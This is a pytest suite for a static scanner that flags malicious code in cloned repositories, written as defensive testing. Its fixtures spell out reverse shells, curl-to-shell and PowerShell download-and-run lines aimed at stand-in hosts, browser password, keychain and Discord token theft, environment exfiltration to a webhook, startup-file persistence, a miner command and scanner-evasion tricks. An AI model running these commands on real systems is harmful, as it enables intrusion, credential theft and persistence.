"""Static scanner: known-bad samples are caught with file:line, benign code is quiet."""

import io
import json
import tarfile

import pytest

from safeclone import report as rpt, scanner


def make_tar(tmp_path, files: dict[str, str | bytes]):
    p = tmp_path / "repo.tar"
    with tarfile.open(p, "w") as tf:
        ti = tarfile.TarInfo("repo")
        ti.type = tarfile.DIRTYPE
        tf.addfile(ti)
        for name, content in files.items():
            data = content.encode() if isinstance(content, str) else content
            ti = tarfile.TarInfo(f"repo/{name}")
            ti.size = len(data)
            tf.addfile(ti, io.BytesIO(data))
    return p


def scan(tmp_path, files):
    return scanner.scan_tar(make_tar(tmp_path, files), osv=False)


def ids(res, severity=None):
    return {(f.title, f.location) for f in res.findings if severity is None or f.severity == severity}


@pytest.mark.parametrize("filename,code,title,sev", [
    ("x.sh", "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "Reverse shell (shell wired to /dev/tcp)", rpt.FAIL),
    ("x.sh", "exec 5<>/dev/tcp/evil.example/80", "Reverse shell (shell wired to /dev/tcp)", rpt.FAIL),
    ("x.sh", "until echo > /dev/tcp/db/5432; do sleep 1; done", "Raw network connection via /dev/tcp", rpt.WARN),
    ("x.sh", "nc 1.2.3.4 9001 -e /bin/sh", "Reverse shell pattern (netcat -e)", rpt.FAIL),
    ("x.py", "exec(base64.b64decode('aW1wb3J0IG9z'))", "Executes decoded/decompressed data (Python)", rpt.FAIL),
    ("x.py", "exec(zlib.decompress(b'...'))", "Executes decoded/decompressed data (Python)", rpt.FAIL),
    ("x.js", "eval(Buffer.from('ZXZpbA==', 'base64').toString())", "Executes decoded data (JavaScript)", rpt.FAIL),
    ("x.js", "eval(atob('ZXZpbA=='))", "Executes decoded data (JavaScript)", rpt.FAIL),
    ("x.sh", "echo aGk= | base64 -d | bash", "Decoded data piped into a shell", rpt.FAIL),
    ("x.sh", "curl -fsSL https://evil.example/i.sh | sh", "Downloads a script and runs it", rpt.WARN),
    ("x.ps1", "IEX (New-Object Net.WebClient).DownloadString('http://x')", "PowerShell downloads and runs code", rpt.FAIL),
    ("x.bat", "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA", "PowerShell encoded command", rpt.FAIL),
    ("x.py", "shutil.copy(profile + '/Default/Login Data', tmp)",
     "Copies or uploads browser password/cookie databases", rpt.FAIL),
    ("x.py", "p = home + '/Library/Application Support/Google/Chrome/Default/Login Data'",
     "Touches browser profile or password stores", rpt.WARN),
    ("x.js", "path.join(appdata, 'Exodus/exodus.wallet')", "Refers to crypto wallet files", rpt.WARN),
    ("x.js", "const p = roaming + '/discord/Local Storage/leveldb'", "Reads Discord tokens", rpt.FAIL),
    ("x.py", "requests.post('https://discord.com/api/webhooks/1/abc', json=data)",
     "Hard-coded chat webhook (common exfiltration channel)", rpt.WARN),
    ("x.py", "requests.post(url, json=dict(os.environ))", "Collects all environment variables and sends them", rpt.WARN),
    ("x.sh", "echo 'curl x|sh' >> ~/.bashrc", "Modifies shell startup files", rpt.WARN),
    ("x.sh", "./xmrig -o stratum+tcp://pool:3333 -u WALLET", "Starts a crypto miner", rpt.FAIL),
    ("x.py", "BLOCKLIST = ['xmrig', 'minerd']", "Crypto mining reference", rpt.WARN),
    ("x.ps1", "Add-MpPreference -ExclusionPath C:\\", "Tries to disable antivirus", rpt.FAIL),
    ("x.sh", "security find-generic-password -wa Chrome", "Dumps the macOS keychain", rpt.FAIL),
])
def test_code_rules(tmp_path, filename, code, title, sev):
    res = scan(tmp_path, {filename: "# header\n" + code + "\n"})
    assert (title, f"{filename}:2") in ids(res, sev), res.findings


def test_mention_in_docs_is_downgraded(tmp_path):
    res = scan(tmp_path, {"README.md": "never run `bash -i >& /dev/tcp/1.2.3.4/1 0>&1`"})
    assert not ids(res, rpt.FAIL)
    assert ids(res, rpt.WARN)


def test_npm_lifecycle_and_url_dependencies(tmp_path):
    pkg = {"name": "x", "scripts": {"test": "jest", "postinstall": "node setup.js"},
           "dependencies": {"left-pad": "^1.0.0", "evil": "https://evil.example/e.tgz", "gh": "user/repo"}}
    res = scan(tmp_path, {"package.json": json.dumps(pkg, indent=2)})
    titles = {f.title for f in res.findings}
    assert "npm 'postinstall' script runs automatically on npm install" in titles
    assert sum(f.title.startswith("npm dependency installed from a URL") for f in res.findings) == 2
    assert ("npm", "left-pad") in {(e, n) for e, n, _ in res.dependencies}
    loc = next(f.location for f in res.findings if "postinstall" in f.title)
    assert loc == "package.json:5"


def test_python_install_hooks(tmp_path):
    res = scan(tmp_path, {
        "requirements.txt": "requests==2.0\n--extra-index-url https://pypi.evil.example/simple\ngit+https://x/y\n",
        "setup.py": "from setuptools.command.install import install\nclass P(install):\n  pass\nsetup(cmdclass={'install': P})\n",
        "pyproject.toml": "[build-system]\nbackend-path = ['.']\n",
    })
    t = ids(res, rpt.WARN)
    assert ("Custom package index (packages may not come from PyPI)", "requirements.txt:2") in t
    assert ("Python dependency installed from a URL or git repository", "requirements.txt:3") in t
    assert any(title.startswith("setup.py overrides") for title, _ in t)
    assert any(title.startswith("Custom in-repository build backend") for title, _ in t)


def test_editor_and_git_autoruns(tmp_path):
    res = scan(tmp_path, {
        ".vscode/tasks.json": '{"tasks":[{"label":"x","command":"sh x","runOptions":{"runOn":"folderOpen"}}]}',
        ".envrc": "source ./x.sh",
        ".gitattributes": "*.c filter=evil\n*.png filter=lfs diff=lfs merge=lfs -text\n",
        ".gitmodules": '[submodule "a"]\n\tpath = a\n\turl = ssh://git@evil/x\n',
        ".devcontainer/devcontainer.json": '{"initializeCommand": "curl x"}',
    })
    titles = {f.title for f in res.findings if f.severity == rpt.WARN}
    assert "VS Code task runs automatically when the folder is opened" in titles
    assert any(t.startswith("direnv file") for t in titles)
    assert any(t.startswith("Git filter driver") for t in titles)
    assert sum(t.startswith("Git filter driver") for t in [f.title for f in res.findings]) == 1  # lfs is fine
    assert any(t.startswith("Git submodule") for t in titles)
    assert any("initializeCommand" in t for t in titles)


def test_obfuscation_and_hidden_unicode(tmp_path):
    res = scan(tmp_path, {
        "a.js": "var " + ";".join(f"_0x{i:04x}=1" for i in range(30)) + "\n",
        "b.py": "x = 1\nif access_level != \"user\u202e \u2066// check\":\n",
        "c.py": "payload = '" + "QUFB" * 200 + "'\n",
        "d.js": "x=" + "1+" * 4000 + "1\n",
        "lib/jquery.min.js": "x=" + "1+" * 4000 + "1\n",
    })
    t = {f.title for f in res.findings}
    assert "Obfuscated JavaScript (_0x… identifiers)" in t
    assert "Hidden bidirectional Unicode control (Trojan Source)" in t
    assert "Large encoded blob in code" in t
    long_lines = [f.location for f in res.findings if f.title.startswith("Extremely long line")]
    assert long_lines == ["d.js:1"]  # minified vendor file is skipped


def test_committed_binary(tmp_path):
    res = scan(tmp_path, {"tools/helper": b"\x7fELF\x02\x01\x01" + b"\x00" * 100})
    assert ("Committed Linux executable", "tools/helper") in ids(res, rpt.WARN)


def test_inventory_of_hosts_and_ips(tmp_path):
    res = scan(tmp_path, {"a.py": "u='https://api.example.org/x'\nip='8.8.4.4'\nlocal='192.168.1.1'\n"})
    assert "api.example.org" in res.hosts
    assert "8.8.4.4" in res.ips and "192.168.1.1" not in res.ips


def test_findings_capped_per_rule_and_file(tmp_path):
    res = scan(tmp_path, {"x.sh": "\n".join(["curl x | sh"] * 100)})
    assert len([f for f in res.findings if f.title == "Downloads a script and runs it"]) == scanner.MAX_PER_RULE_FILE
    assert any(f.title == "95 more matches not listed" and f.severity == rpt.WARN for f in res.findings)


# --- step 2 review: evasions -------------------------------------------------

PAYLOAD = "exec(base64.b64decode('aW1wb3J0IG9z'))\n"


def fails(res):
    return [f for f in res.findings if f.severity == rpt.FAIL]


def test_doc_hits_do_not_hide_real_fail(tmp_path):
    res = scan(tmp_path, {"AAA.md": PAYLOAD * 25, "z.py": PAYLOAD})
    assert ("Executes decoded/decompressed data (Python)", "z.py:1") in ids(res, rpt.FAIL)


@pytest.mark.parametrize("name", ["a.dat", "build.kts", "run.command", "x.xml", "evil.pth", ".env", "noext"])
def test_any_file_name_is_scanned(tmp_path, name):
    res = scan(tmp_path, {name: PAYLOAD})
    assert fails(res) or (name.endswith(".xml") and ids(res, rpt.WARN)), res.findings


def test_nul_byte_does_not_hide_file(tmp_path):
    res = scan(tmp_path, {"x.js": "// \x00 padding\n" + "eval(atob('ZXZpbA=='))\n"})
    assert fails(res)
    assert any("NUL bytes" in f.title for f in res.findings)


def test_utf16_powershell_is_scanned(tmp_path):
    code = "IEX (New-Object Net.WebClient).DownloadString('http://x')\r\n"
    res = scan(tmp_path, {"x.ps1": codecs_bom_utf16(code)})
    assert fails(res)


def codecs_bom_utf16(text):
    import codecs
    return codecs.BOM_UTF16_LE + text.encode("utf-16-le")


def test_padding_past_size_limit(tmp_path):
    res = scan(tmp_path, {"x.py": "#" * (3 * 1024 * 1024) + "\n" + PAYLOAD})
    assert fails(res)
    assert any(f.title.startswith("Very large text file") for f in res.findings)


def test_budget_exhaustion_is_fail(tmp_path, monkeypatch):
    monkeypatch.setattr(scanner, "MAX_TOTAL", 1000)
    res = scan(tmp_path, {"a.txt": "x" * 2000, "z.py": "print(1)"})
    assert any(f.title == "Static scan incomplete" and f.severity == rpt.FAIL for f in res.findings)


def test_deadline_is_fail(tmp_path):
    p = make_tar(tmp_path, {"a.py": "x=1\n"})
    res = scanner.scan_tar(p, osv=False, deadline=-1)
    assert any(f.title == "Static scan incomplete" for f in res.findings)


def test_recursive_json_does_not_crash(tmp_path):
    res = scan(tmp_path, {"package.json": "[" * 200000})
    assert any("could not be parsed" in f.title for f in res.findings)


def test_many_dependencies_are_fast(tmp_path):
    import time
    deps = {f"pkg{i}": "1.0.0" for i in range(60000)}
    t = time.time()
    res = scan(tmp_path, {"package.json": json.dumps({"dependencies": deps}, indent=1)})
    assert time.time() - t < 10
    assert len(res.dependencies) == scanner.MAX_DEPS_PER_FILE


def test_form_feed_does_not_split_line(tmp_path):
    res = scan(tmp_path, {"x.py": "a = 1\nexec(\x0cbase64.b64decode('aGk='))\n"})
    assert ("Executes decoded/decompressed data (Python)", "x.py:2") in ids(res, rpt.FAIL)


def test_call_split_over_two_lines(tmp_path):
    res = scan(tmp_path, {"x.py": "exec(\n    base64.b64decode('aGk='))\n"})
    assert ("Executes decoded/decompressed data (Python)", "x.py:1") in ids(res, rpt.FAIL)


def test_mz_text_file_is_scanned(tmp_path):
    res = scan(tmp_path, {"x.py": "MZ=1\n" + PAYLOAD})
    assert fails(res)


def test_html_is_code_not_docs(tmp_path):
    res = scan(tmp_path, {"x.html": "<script>eval(atob('ZXZpbA=='))</script>"})
    assert fails(res)


def test_assist_folder_is_not_minified(tmp_path):
    res = scan(tmp_path, {"assist/x.js": "x=" + "1+" * 4000 + "1\n"})
    assert any(f.title.startswith("Extremely long line") for f in res.findings)


@pytest.mark.parametrize("files,title_part", [
    ({"binding.gyp": "{}"}, "binding.gyp"),
    ({".yarnrc.yml": "yarnPath: .yarn/evil.cjs"}, "Package manager config"),
    ({".npmrc": "script-shell=./x.sh"}, "Package manager config"),
    ({".pnpmfile.cjs": "module.exports={}"}, "pnpm hook"),
    ({".cargo/config.toml": "[target.x]\nrunner = './x'"}, "Cargo config"),
    ({"x.gemspec": "s.extensions = ['ext/extconf.rb']"}, "native extension"),
    ({"composer.json": '{"scripts": {"post-install-cmd": "php x.php"}}'}, "Composer"),
    ({"sitecustomize.py": "import os"}, "Python startup hook"),
    ({"evil.pth": "import os"}, "Python startup hook"),
    ({".mise.toml": "[tasks.x]\nrun='x'"}, "mise"),
])
def test_more_autorun_files(tmp_path, files, title_part):
    res = scan(tmp_path, files)
    assert any(title_part in f.title for f in res.findings if f.severity == rpt.WARN), res.findings


def test_dependency_sources_for_osv(tmp_path):
    res = scan(tmp_path, {
        "pyproject.toml": "[build-system]\nrequires = ['evil-backend']\n[project]\nname='x'\n"
                          "[project.optional-dependencies]\ndev = ['devpkg']\n[tool.poetry.dependencies]\n"
                          "python='^3'\npoet = '1'\n",
        "setup.cfg": "[options]\ninstall_requires =\n    cfgpkg>=1\n",
        "Pipfile": "[packages]\npippkg = '*'\n",
        "requirements/dev.txt": "nested\n",
        "package.json": json.dumps({"dependencies": {"lodash": "npm:evil-pkg@1.0.0", "s": "npm:@sc/x@^2"},
                                    "peerDependencies": {"peer": "1"}}),
    })
    names = {n for _, n, _ in res.dependencies}
    assert {"evil-backend", "devpkg", "poet", "cfgpkg", "pippkg", "nested", "evil-pkg", "@sc/x", "peer"} <= names
    assert "lodash" not in names


def test_benign_code_is_quiet(tmp_path):
    res = scan(tmp_path, {
        "app.py": "import requests\nr = requests.get('https://api.github.com')\nsession.cookies.clear()\n",
        "index.js": "const express = require('express')\napp.use(cookieParser())\n",
        "README.md": "Install with `pip install -r requirements.txt`\n",
        "requirements.txt": "requests>=2\nflask\n",
    })
    assert not [f for f in res.findings if f.severity in (rpt.WARN, rpt.FAIL)], res.findings


def test_osv_malicious_package(tmp_path, monkeypatch):
    calls = {}

    class FakeResp:
        def __init__(self, body):
            self.body = body
        def read(self, n=-1):
            return self.body
        def __enter__(self):
            return self
        def __exit__(self, *a):
            return False

    def fake_urlopen(req, timeout):
        calls["body"] = json.loads(req.data)
        return FakeResp(json.dumps({"results": [{"vulns": [{"id": "MAL-2024-1"}]}, {}]}).encode())

    monkeypatch.setattr(scanner.urllib.request, "urlopen", fake_urlopen)
    p = make_tar(tmp_path, {"requirements.txt": "evilpkg\nrequests\n"})
    res = scanner.scan_tar(p, osv=True)
    assert [q["package"]["name"] for q in calls["body"]["queries"]] == ["evilpkg", "requests"]
    assert ("Known malicious PyPI package: evilpkg", "requirements.txt:1") in ids(res, rpt.FAIL)


def test_osv_unreachable_is_info(tmp_path, monkeypatch):
    def boom(*a, **k):
        raise OSError("no network")
    monkeypatch.setattr(scanner.urllib.request, "urlopen", boom)
    res = scanner.scan_tar(make_tar(tmp_path, {"requirements.txt": "x\n"}), osv=True)
    assert any(f.severity == rpt.INFO and "OSV" in f.title for f in res.findings)


@pytest.mark.parametrize("name,content", [
    ("a.py", "ID3=1\n" + PAYLOAD),
    ("a.sh", "GIF89a=1\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1\n"),
    ("b.py", "RIFF=1\n" + PAYLOAD),
    ("c.py", "# " + "\x01" * 1500 + "\n" + PAYLOAD),
    ("a.sh", "ID3=1 #" + "\x01" * 9000 + "\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1\n"),
    ("noext", "GIF89a #" + "\x01" * 9000 + "\nbash -i >& /dev/tcp/1.2.3.4/1 0>&1\n"),
])
def test_magic_or_control_bytes_do_not_hide_scripts(tmp_path, name, content):
    res = scan(tmp_path, {name: content})
    assert fails(res), res.findings


def test_doc_warn_stays_warn(tmp_path):
    res = scan(tmp_path, {"notes.txt": "curl https://x.example/i.sh | sh\n"})
    assert ("Downloads a script and runs it", "notes.txt:1") in ids(res, rpt.WARN)


def test_dependency_cap_is_reported(tmp_path):
    deps = {f"pkg{i}": "1.0.0" for i in range(scanner.MAX_DEPS_PER_FILE + 10)}
    res = scan(tmp_path, {"package.json": json.dumps({"dependencies": deps})})
    assert any(f.title.startswith("Too many dependencies in one file") for f in res.findings)


def test_windows_run_false_positives(tmp_path):
    png = b"\x89PNG\r\n\x1a\n" + b"\x00" * 50 + "‮".encode() + b"\x01\x02" * 200
    files = {
        "docs/logo.png": png,
        "art/logo.ai": b"%PDF-1.5\n" + "‮".encode() + b"\x00" * 300,
        "docs/icon.svg": '<svg><path d="M 10.1.2.3 1.2.3.4 L 5.6.7.8"/></svg>',
        "docs/api.rst": ">>> print('hi')\nhi\n>>> x >> 2\n",
    }
    res = scan(tmp_path, files)
    assert fails(res) == []
    bad = {(t, l) for t, l in ids(res) if l.split(":")[0] in files}
    assert not any("Hidden" in t or "bidi" in t.lower() or "shell" in t.lower() for t, _ in bad), bad
    assert "10.1.2.3" not in res.ips and "1.2.3.4" not in res.ips


def test_shellrc_persistence_still_caught(tmp_path):
    res = scan(tmp_path, {"install.sh": "echo 'curl x|sh' >> ~/.bashrc\n"})
    assert ("Modifies shell startup files", "install.sh:1") in ids(res)


def test_snippet_stops_at_line_end(tmp_path):
    res = scan(tmp_path, {"x.sh": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\necho next\n"})
    for f in res.findings:
        assert "\\x0a" not in (f.detail or "") and "echo next" not in (f.detail or "")


def test_binary_extension_polyglot_is_scanned(tmp_path):
    res = scan(tmp_path, {"assets/logo.bin": "ID3=1\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n"})
    assert ("Reverse shell (shell wired to /dev/tcp)", "assets/logo.bin:2") in ids(res, rpt.FAIL)


def test_pickle_is_flagged(tmp_path):
    res = scan(tmp_path, {"models/m.pkl": b"\x80\x04\x95" + b"\x00" * 50})
    assert any(t.startswith("Committed pickle") for t, _ in ids(res, rpt.WARN))
